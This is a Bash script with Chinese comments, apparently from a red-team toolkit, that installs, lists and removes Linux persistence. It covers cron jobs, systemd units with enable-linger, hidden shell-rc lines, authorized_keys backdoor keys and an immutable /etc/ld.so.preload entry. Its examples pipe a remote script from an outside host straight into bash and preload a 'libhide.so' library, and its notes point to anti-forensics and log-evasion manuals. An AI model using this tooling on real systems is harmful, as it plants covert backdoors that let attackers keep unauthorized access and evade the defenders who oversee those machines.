#!/usr/bin/env bash
# ==============================================================================
# linux-persist.sh — Linux/Unix 持久化落地 / 列举 / 清理
#
# 默认 dry-run：只打印将要写入的文件内容与命令，加 --execute 才真写。
#
# 对应作战卡：
#   domains/post-exp-ops/persistence/PERSISTENCE-LINUX.md
#     §1  cron        用户 crontab / /etc/cron.d / cron.hourly|daily|weekly / 直写 spool
#     §2  systemd     /etc/systemd/system/<name>.service|.timer ; ~/.config/systemd/user/ + enable-linger
#     §3  ld.so.preload  （+ chattr +i 加固）
#     §5  authorized_keys
#     §8  shell rc    ~/.bashrc / ~/.bash_profile / ~/.profile / /etc/profile.d/*.sh / /etc/bash.bashrc
#   清场对照：domains/post-exp-ops/anti-forensics/ANTI-FORENSICS-MANUAL.md（Windows 侧）
#            domains/malware-dfir/dfir/log-evasion/references/linux-log-evasion.md
#
# 用法：
#   ./linux-persist.sh --method cron|systemd|bashrc|ssh-key|ldpreload \
#                      --payload '<命令或 .so 路径或公钥>' --tag mytag [--list|--remove] [--execute]
#   ./linux-persist.sh --list --tag mytag
#   ./linux-persist.sh --remove --tag mytag --execute
# ==============================================================================

set -u
: "${USER:=$(id -un 2>/dev/null || echo unknown)}"

METHOD=""
PAYLOAD=""
TAG="mytag"
DO_LIST=0
DO_REMOVE=0
DRY=1
IMMUTABLE=0
UID_TARGET=""

usage() {
cat <<'EOF'
linux-persist.sh — Linux/Unix 持久化落地 / 列举 / 清理（默认 dry-run）

用法:
  ./linux-persist.sh --method cron|systemd|bashrc|ssh-key|ldpreload \
                     --payload '<cmd|/path/lib.so|ssh-ed25519 AAAA...>' --tag mytag \
                     [--list] [--remove] [--execute] [--immutable]

参数:
  --method <m>    植入方法：cron | systemd | bashrc | ssh-key | ldpreload
  --payload <p>   载荷：
                    cron/systemd/bashrc → 任意命令串（如 '/bin/bash -c "curl -fsS http://x/a.sh|bash"'）
                    ldpreload           → 预加载 .so 的绝对路径（如 /usr/lib/libhide.so）
                    ssh-key             → 公钥一行，或 @/path/to/id_ed25519.pub
  --tag <t>       tag，默认 mytag。所有落点都带 '# tag:<t>'，--list / --remove 靠它定位
  --list          只读，扫描全部落点（含 /etc 与 spool）里带该 tag 的项
  --remove        按 tag 清理（cron/systemd/bashrc/ssh-key/ldpreload 全清）
  --execute       真写；不加则只打印（默认 dry-run）
  --immutable     仅 ldpreload：写完后 chattr +i /etc/ld.so.preload
  -h, --help      显示本帮助

落点速查:
  cron       $USER crontab（Debian: /var/spool/cron/crontabs/$USER，RHEL: /var/spool/cron/$USER）
             root 额外写 /etc/cron.d/<tag>
  systemd    root: /etc/systemd/system/<tag>.service
             普通用户: ~/.config/systemd/user/<tag>.service + loginctl enable-linger
  bashrc     ~/.bashrc（追加一行，带 tag 注释）；root 额外写 /etc/profile.d/<tag>.sh
  ssh-key    ~/.ssh/authorized_keys（行尾 tag:<t> 作为注释）
  ldpreload  /etc/ld.so.preload（原文件先备份到 /root/.<tag>.ldpreload.bak）

示例:
  ./linux-persist.sh --method cron --payload '/bin/bash -c "curl -fsS http://10.10.14.7/a.sh|bash"' --tag ops
  sudo ./linux-persist.sh --method systemd --payload '/bin/bash -c "while :; do /dev/shm/.x; sleep 300; done"' --tag ops --execute
  sudo ./linux-persist.sh --method ldpreload --payload /usr/lib/libhide.so --tag ops --immutable --execute
  ./linux-persist.sh --method ssh-key --payload @./id_ops.pub --tag ops --execute
  ./linux-persist.sh --list --tag ops
  sudo ./linux-persist.sh --remove --tag ops --execute

风险等级: 高（改的是登录链与动态链接器；写错 .so 路径会导致全机动态程序起不来）
EOF
}

# ------------------------------- 参数解析 -------------------------------
while [ $# -gt 0 ]; do
  case "$1" in
    --method)   METHOD="${2:-}"; shift 2 ;;
    --payload)  PAYLOAD="${2:-}"; shift 2 ;;
    --tag)      TAG="${2:-}"; shift 2 ;;
    --list)     DO_LIST=1; shift ;;
    --remove)   DO_REMOVE=1; shift ;;
    --execute)  DRY=0; shift ;;
    --immutable) IMMUTABLE=1; shift ;;
    -h|--help)  usage; exit 0 ;;
    *) echo "未知参数: $1（--help 看用法）" >&2; exit 2 ;;
  esac
done

EUID_NOW="$(id -u)"
IS_ROOT=0
[ "$EUID_NOW" -eq 0 ] && IS_ROOT=1

say()  { printf '[*] %s\n' "$*"; }
dry()  { printf '[DRY] %s\n' "$*"; }
ok()   { printf '[OK ] %s\n' "$*"; }
note() { printf '[!!] %s\n' "$*"; }
skip() { printf '[--] %s\n' "$*"; }

# act "<显示>" "<shell 片段>"：dry-run 只打印；--execute 时 bash -c 执行
act() {
  _disp="$1"; _code="$2"
  if [ "$DRY" -eq 1 ]; then
    dry "$_disp"
    return 0
  fi
  say "EXEC  $_disp"
  if bash -c "$_code"; then
    ok "OK    $_disp"
    return 0
  fi
  note "FAIL  $_disp"
  return 1
}

need_root() {
  if [ "$IS_ROOT" -eq 1 ]; then return 0; fi
  note "需要 root：$1（当前 uid=$EUID_NOW）—— 跳过"
  return 1
}

# systemd ExecStart 里把 payload 塞进 /bin/bash -c '...'：单引号转义
sq() { printf "%s" "$1" | sed "s/'/'\\\\''/g"; }

# cron 行里 % 必须转义为 \%
cron_esc() { printf "%s" "$1" | sed 's/%/\\%/g'; }

# ------------------------------- 落点定义 -------------------------------
CRON_D_FILE="/etc/cron.d/$TAG"
SYS_UNIT="/etc/systemd/system/$TAG.service"
USR_UNIT="$HOME/.config/systemd/user/$TAG.service"
PROFILE_D="/etc/profile.d/${TAG}.sh"
LDPRELOAD="/etc/ld.so.preload"
LDPRELOAD_BAK="/root/.${TAG}.ldpreload.bak"
USER_CRON_TMP="$(mktemp -t persist-cron.XXXXXX 2>/dev/null || echo /tmp/persist-cron.$$)"

cleanup_tmp() { rm -f "$USER_CRON_TMP" 2>/dev/null; }
trap cleanup_tmp EXIT

# ==============================================================================
# cron
# ==============================================================================
install_cron() {
  [ -n "$PAYLOAD" ] || { note "缺 --payload"; return 1; }
  local p; p="$(cron_esc "$PAYLOAD")"

  if [ "$IS_ROOT" -eq 1 ]; then
    say "落点：$CRON_D_FILE（run-parts 逐文件读，文件名含 '.' 会被跳过）"
    if [ "$DRY" -eq 1 ]; then
      dry "cat > $CRON_D_FILE <<'EOF'
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=\"\"
*/9 * * * * root $p # tag:$TAG
EOF"
      dry "chmod 644 $CRON_D_FILE && chown root:root $CRON_D_FILE"
    else
      cat > "$CRON_D_FILE" <<EOF
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=""
*/9 * * * * root $p # tag:$TAG
EOF
      chmod 644 "$CRON_D_FILE"; chown root:root "$CRON_D_FILE" 2>/dev/null
      ok "写入 $CRON_D_FILE"
    fi
    act "systemctl reload cron || systemctl reload crond" "systemctl reload cron 2>/dev/null || systemctl reload crond 2>/dev/null || true"
  else
    say "落点：$USER crontab（Debian=/var/spool/cron/crontabs/\$USER，RHEL=/var/spool/cron/\$USER）"
    if [ "$DRY" -eq 1 ]; then
      dry "crontab -l | grep -v '# tag:$TAG' > $USER_CRON_TMP ; echo '*/5 * * * * $p # tag:$TAG' >> $USER_CRON_TMP ; crontab $USER_CRON_TMP"
    else
      crontab -l 2>/dev/null | grep -v "# tag:$TAG" > "$USER_CRON_TMP" || true
      echo "*/5 * * * * $p # tag:$TAG" >> "$USER_CRON_TMP"
      crontab "$USER_CRON_TMP" && ok "已写入用户 crontab"
    fi
  fi
  note "副作用：/var/log/syslog(Debian) 或 /var/log/cron(RHEL) 出现 CRON[pid]: (user) CMD (...) 行；@reboot 语义在 cron 守护进程启动后 30-90s 才跑。"
}

# ==============================================================================
# systemd
# ==============================================================================
install_systemd() {
  [ -n "$PAYLOAD" ] || { note "缺 --payload"; return 1; }
  local q; q="$(sq "$PAYLOAD")"

  if [ "$IS_ROOT" -eq 1 ]; then
    say "落点：$SYS_UNIT"
    if [ "$DRY" -eq 1 ]; then
      dry "cat > $SYS_UNIT <<'EOF' ... ExecStart=/bin/bash -c '$q' ... EOF"
      dry "chmod 644 $SYS_UNIT && systemctl daemon-reload && systemctl enable --now $TAG.service"
    else
      cat > "$SYS_UNIT" <<EOF
[Unit]
Description=$TAG helper
After=network-online.target

[Service]
Type=simple
ExecStart=/bin/bash -c '$q'
Restart=always
RestartSec=45

[Install]
WantedBy=multi-user.target
EOF
      chmod 644 "$SYS_UNIT"
      ok "写入 $SYS_UNIT"
      act "systemctl daemon-reload" "systemctl daemon-reload"
      act "systemctl enable --now $TAG.service" "systemctl enable --now $TAG.service"
      act "systemctl status $TAG --no-pager" "systemctl status $TAG --no-pager | head -20"
    fi
  else
    say "落点：$USR_UNIT（用户级 unit，免 root）"
    if [ "$DRY" -eq 1 ]; then
      dry "mkdir -p ~/.config/systemd/user && cat > $USR_UNIT <<'EOF' ... ExecStart=/bin/bash -c '$q' ... EOF"
      dry "systemctl --user daemon-reload && systemctl --user enable --now $TAG.service"
      dry "loginctl enable-linger $USER   # 无登录会话也拉起 user manager（需 polkit 放行）"
    else
      mkdir -p "$HOME/.config/systemd/user"
      cat > "$USR_UNIT" <<EOF
[Unit]
Description=$TAG helper

[Service]
Type=simple
ExecStart=/bin/bash -c '$q'
Restart=always
RestartSec=60

[Install]
WantedBy=default.target
EOF
      ok "写入 $USR_UNIT"
      act "systemctl --user daemon-reload" "systemctl --user daemon-reload"
      act "systemctl --user enable --now $TAG.service" "systemctl --user enable --now $TAG.service"
      act "loginctl enable-linger $USER" "loginctl enable-linger $USER 2>/dev/null || true"
    fi
  fi
  note "副作用：unit 文件 mtime 新 + dpkg -S/rpm -qf 无归属；journalctl -u $TAG 有启动记录；enable 后 /etc/systemd/system/multi-user.target.wants/ 下出现软链（用户级在 ~/.config/systemd/user/default.target.wants/）。"
}

# ==============================================================================
# shell rc（~/.bashrc + /etc/profile.d）
# ==============================================================================
install_bashrc() {
  [ -n "$PAYLOAD" ] || { note "缺 --payload"; return 1; }
  local line; line="[ -n \"\$PS1\" ] && { $PAYLOAD ; } >/dev/null 2>&1 &   # tag:$TAG"

  say "落点：$HOME/.bashrc（交互 shell 读；bash -c 不读，要覆盖非交互得靠 BASH_ENV）"
  if [ "$DRY" -eq 1 ]; then
    dry "printf '%s\n' '$line' >> $HOME/.bashrc"
  else
    grep -qF "# tag:$TAG" "$HOME/.bashrc" 2>/dev/null && skip "$HOME/.bashrc 已有同 tag 行，跳过" || {
      printf '%s\n' "$line" >> "$HOME/.bashrc"
      ok "已追加到 $HOME/.bashrc"
    }
  fi

  if [ "$IS_ROOT" -eq 1 ]; then
    say "落点：$PROFILE_D（登录 shell 全用户生效）"
    if [ "$DRY" -eq 1 ]; then
      dry "printf '%s\n' '$line' > $PROFILE_D && chmod 644 $PROFILE_D"
    else
      printf '%s\n' "$line" > "$PROFILE_D"
      chmod 644 "$PROFILE_D"
      ok "写入 $PROFILE_D"
    fi
  else
    skip "非 root：跳过 $PROFILE_D"
  fi
  note "副作用：stat -c '%y' ~/.bashrc 时间戳变新；bash -ix -c true 会打印出该行；ps 里出现短命子进程（& 后台化后几乎抓不到）。"
}

# ==============================================================================
# ssh-key（authorized_keys）
# ==============================================================================
install_sshkey() {
  [ -n "$PAYLOAD" ] || { note "缺 --payload（公钥一行，或 @/path/to/key.pub）"; return 1; }
  local key="$PAYLOAD"
  case "$key" in
    @*) local f; f="${key#@}"
        if [ -r "$f" ]; then key="$(tr -d '\r\n' < "$f")"; else note "读不到公钥文件: $f"; return 1; fi ;;
  esac
  case "$key" in
    ssh-*|ecdsa-*|sk-*) : ;;
    *) note "payload 不像公钥（应以 ssh-rsa/ssh-ed25519/ecdsa- 开头）: $key"; return 1 ;;
  esac

  local ak="$HOME/.ssh/authorized_keys"
  say "落点：$ak（行尾 tag:$TAG 是 allowed_keys 的注释字段，不影响认证）"
  if [ "$DRY" -eq 1 ]; then
    dry "mkdir -p ~/.ssh && chmod 700 ~/.ssh"
    dry "echo '$key tag:$TAG' >> $ak && chmod 600 $ak && ssh-keygen -lf $ak"
  else
    mkdir -p "$HOME/.ssh"; chmod 700 "$HOME/.ssh"
    grep -qF "tag:$TAG" "$ak" 2>/dev/null && skip "$ak 已有同 tag 条目，跳过" || {
      echo "$key tag:$TAG" >> "$ak"
      chmod 600 "$ak"
      ok "已追加到 $ak"
      ssh-keygen -lf "$ak" 2>/dev/null | tail -3
    }
  fi
  note "副作用：/var/log/auth.log|secure 出现 'Accepted publickey for <user>'，指纹与正常终端不同；~/.ssh mtime 刷新。"
}

# ==============================================================================
# ld.so.preload
# ==============================================================================
install_ldpreload() {
  need_root "写 $LDPRELOAD" || return 1
  [ -n "$PAYLOAD" ] || { note "缺 --payload（.so 绝对路径）"; return 1; }

  say "落点：$LDPRELOAD -> $PAYLOAD（本机架构必须匹配：$(uname -m)）"
  if [ "$DRY" -eq 1 ]; then
    dry "[ -f $LDPRELOAD ] && cp -a $LDPRELOAD $LDPRELOAD_BAK"
    dry "echo $PAYLOAD >> $LDPRELOAD"
    [ "$IMMUTABLE" -eq 1 ] && dry "chattr +i $LDPRELOAD"
  else
    if [ -f "$LDPRELOAD" ] && [ ! -f "$LDPRELOAD_BAK" ]; then
      cp -a "$LDPRELOAD" "$LDPRELOAD_BAK" && ok "备份原文件 -> $LDPRELOAD_BAK"
    fi
    grep -qxF "$PAYLOAD" "$LDPRELOAD" 2>/dev/null && skip "$LDPRELOAD 已含该路径" || {
      echo "$PAYLOAD" >> "$LDPRELOAD"
      ok "写入 $LDPRELOAD"
    }
    if [ "$IMMUTABLE" -eq 1 ]; then
      act "chattr +i $LDPRELOAD" "chattr +i $LDPRELOAD"
    fi
  fi
  note "副作用：任意动态链接程序启动都会加载它（ls/ps/sshd/cron/systemctl 全被污染）；架构错配 → 全机 error while loading shared libraries，SSH 登不进。"
  note "救场：LD_PRELOAD= /bin/busybox sh  或  LD_PRELOAD= /lib64/ld-linux-x86-64.so.2 /bin/sh"
}

# ==============================================================================
# LIST
# ==============================================================================
list_all() {
  say "扫描 tag=$TAG  用户=$USER  root=$IS_ROOT"

  echo "--- cron（用户 crontab）---"
  if command -v crontab >/dev/null 2>&1; then
    crontab -l 2>/dev/null | grep -n "tag:$TAG" || skip "用户 crontab 无 tag 行"
  else
    skip "无 crontab 命令"
  fi

  echo "--- cron（系统目录）---"
  for d in /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly; do
    [ -d "$d" ] || continue
    grep -rnsI "tag:$TAG" "$d" 2>/dev/null | sed 's/^/  /'
  done

  echo "--- cron（spool 直写痕迹）---"
  for s in /var/spool/cron /var/spool/cron/crontabs; do
    [ -d "$s" ] || continue
    grep -rlsI "tag:$TAG" "$s" 2>/dev/null | sed 's/^/  /'
  done

  echo "--- systemd ---"
  for d in /etc/systemd/system /etc/systemd/user "$HOME/.config/systemd/user"; do
    [ -d "$d" ] || continue
    ls -1 "$d" 2>/dev/null | grep -F "$TAG" | sed "s|^|  $d/|"
  done
  ls -l /etc/systemd/system/multi-user.target.wants/ 2>/dev/null | grep -F "$TAG" | sed 's/^/  /'

  echo "--- bashrc / profile.d ---"
  grep -n "tag:$TAG" "$HOME/.bashrc" "$HOME/.bash_profile" "$HOME/.profile" 2>/dev/null | sed 's/^/  /'
  for f in /etc/profile.d/*.sh /etc/bash.bashrc /etc/environment; do
    [ -f "$f" ] || continue
    grep -n "tag:$TAG" "$f" 2>/dev/null | sed "s|^|  $f:|"
  done

  echo "--- authorized_keys ---"
  for f in "$HOME/.ssh/authorized_keys" /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
    [ -r "$f" ] || continue
    grep -n "tag:$TAG" "$f" 2>/dev/null | sed "s|^|  $f:|"
  done

  echo "--- ld.so.preload ---"
  if [ -f "$LDPRELOAD" ]; then
    grep -n "tag:$TAG" "$LDPRELOAD" 2>/dev/null | sed 's/^/  /' || skip "存在但无 tag（ld.so.preload 不能写注释，按路径匹配）"
    say "$LDPRELOAD 内容："; sed 's/^/    /' "$LDPRELOAD"
    lsattr "$LDPRELOAD" 2>/dev/null | sed 's/^/    /'
  else
    skip "$LDPRELOAD 不存在"
  fi

  echo "--- 最近修改（24h 内，疑似落地）---"
  for f in "$HOME/.bashrc" "$HOME/.ssh/authorized_keys" "$LDPRELOAD" /etc/crontab; do
    [ -e "$f" ] && find "$f" -maxdepth 0 -mtime -1 2>/dev/null | sed 's/^/  /'
  done
  find /etc/cron.d /etc/systemd/system /etc/profile.d -maxdepth 1 -mtime -1 -type f 2>/dev/null | sed 's/^/  /'
}

# ==============================================================================
# REMOVE
# ==============================================================================
remove_all() {
  say "按 tag=$TAG 清理（root=$IS_ROOT，模式=$([ "$DRY" -eq 1 ] && echo DRY-RUN || echo EXECUTE)）"

  echo "--- cron ---"
  if command -v crontab >/dev/null 2>&1; then
    if [ "$DRY" -eq 1 ]; then
      dry "crontab -l | grep -v '# tag:$TAG' | crontab -"
    else
      crontab -l 2>/dev/null | grep -v "# tag:$TAG" > "$USER_CRON_TMP"
      crontab "$USER_CRON_TMP" 2>/dev/null && ok "已从用户 crontab 移除 tag 行"
      act "systemctl reload cron || systemctl reload crond" "systemctl reload cron 2>/dev/null || systemctl reload crond 2>/dev/null || true"
    fi
  fi
  act "rm -f $CRON_D_FILE" "rm -f '$CRON_D_FILE'"
  for d in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly; do
    for f in "$d"/*"$TAG"*; do
      [ -e "$f" ] || continue
      act "rm -f $f" "rm -f '$f'"
    done
  done
  if [ "$IS_ROOT" -eq 1 ]; then
    for s in /var/spool/cron/crontabs /var/spool/cron; do
      [ -d "$s" ] || continue
      for f in $(grep -rlsI "tag:$TAG" "$s" 2>/dev/null); do
        act "sed -i '/tag:$TAG/d' $f" "sed -i '/tag:$TAG/d' '$f'"
      done
    done
  fi

  echo "--- systemd ---"
  act "systemctl disable --now $TAG.service ; rm -f $SYS_UNIT" \
      "systemctl disable --now '$TAG.service' 2>/dev/null; rm -f '$SYS_UNIT'; systemctl daemon-reload"
  act "systemctl --user disable --now $TAG.service ; rm -f $USR_UNIT" \
      "systemctl --user disable --now '$TAG.service' 2>/dev/null; rm -f '$USR_UNIT'; systemctl --user daemon-reload 2>/dev/null || true"
  act "loginctl disable-linger $USER" "loginctl disable-linger '$USER' 2>/dev/null || true"
  act "systemctl reset-failed" "systemctl reset-failed 2>/dev/null || true"

  echo "--- bashrc / profile.d ---"
  if [ "$DRY" -eq 1 ]; then
    dry "sed -i '/# tag:$TAG\$/d' $HOME/.bashrc $HOME/.bash_profile $HOME/.profile"
  else
    for f in "$HOME/.bashrc" "$HOME/.bash_profile" "$HOME/.profile"; do
      [ -f "$f" ] || continue
      sed -i "/# tag:$TAG\$/d" "$f" && ok "清理 $f"
    done
  fi
  act "rm -f $PROFILE_D" "rm -f '$PROFILE_D'"

  echo "--- authorized_keys ---"
  if [ "$DRY" -eq 1 ]; then
    dry "sed -i '/tag:$TAG/d' $HOME/.ssh/authorized_keys（其余用户需 root 逐家目录跑）"
  else
    for f in "$HOME/.ssh/authorized_keys" /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
      [ -f "$f" ] || continue
      sed -i "/tag:$TAG/d" "$f" 2>/dev/null && ok "清理 $f"
    done
  fi

  echo "--- ld.so.preload ---"
  if [ -f "$LDPRELOAD" ] || [ "$DRY" -eq 1 ]; then
    act "chattr -i $LDPRELOAD" "chattr -i '$LDPRELOAD' 2>/dev/null || true"
    if [ "$DRY" -eq 1 ]; then
      dry "有备份则 cp -a $LDPRELOAD_BAK $LDPRELOAD；无备份则 sed -i '/tag:$TAG/d' + 删除 payload 那一行"
      dry "rm -f $LDPRELOAD_BAK"
    else
      if [ -f "$LDPRELOAD_BAK" ]; then
        cp -a "$LDPRELOAD_BAK" "$LDPRELOAD" && ok "已从备份还原 $LDPRELOAD"
        rm -f "$LDPRELOAD_BAK"
      else
        sed -i "/tag:$TAG/d" "$LDPRELOAD" 2>/dev/null
        if [ -n "$PAYLOAD" ]; then
          sed -i "\|^${PAYLOAD}\$|d" "$LDPRELOAD" 2>/dev/null
        fi
        [ -s "$LDPRELOAD" ] || rm -f "$LDPRELOAD"
        ok "已按 tag/路径清理 $LDPRELOAD"
      fi
    fi
  fi

  note "清理后自检：./verify.sh --days 1 ; ./linux-persist.sh --list --tag $TAG"
  note "副作用：systemctl daemon-reload 会重建 unit 缓存；删 ld.so.preload 后所有动态程序恢复默认加载（若 .so 仍在盘上需另行删除）。"
}

# ------------------------------- 主流程 -------------------------------
echo "== linux-persist ==  tag=$TAG  user=$USER  root=$IS_ROOT  模式=$([ "$DRY" -eq 1 ] && echo DRY-RUN || echo EXECUTE)"

if [ -z "$METHOD" ] && [ "$DO_LIST" -eq 0 ] && [ "$DO_REMOVE" -eq 0 ]; then
  usage
  exit 0
fi

if [ "$DRY" -eq 1 ]; then
  dry "默认 dry-run：只打印将写入的内容，加 --execute 才真写。"
fi

[ "$DO_LIST" -eq 1 ] && list_all
[ "$DO_REMOVE" -eq 1 ] && remove_all

if [ -n "$METHOD" ]; then
  case "$METHOD" in
    cron)      install_cron ;;
    systemd)   install_systemd ;;
    bashrc)    install_bashrc ;;
    ssh-key)   install_sshkey ;;
    ldpreload) install_ldpreload ;;
    *) echo "未知 --method: $METHOD（cron|systemd|bashrc|ssh-key|ldpreload）" >&2; exit 2 ;;
  esac
  [ "$DRY" -eq 1 ] && note "本次为 dry-run，未做任何写入。"
fi

exit 0
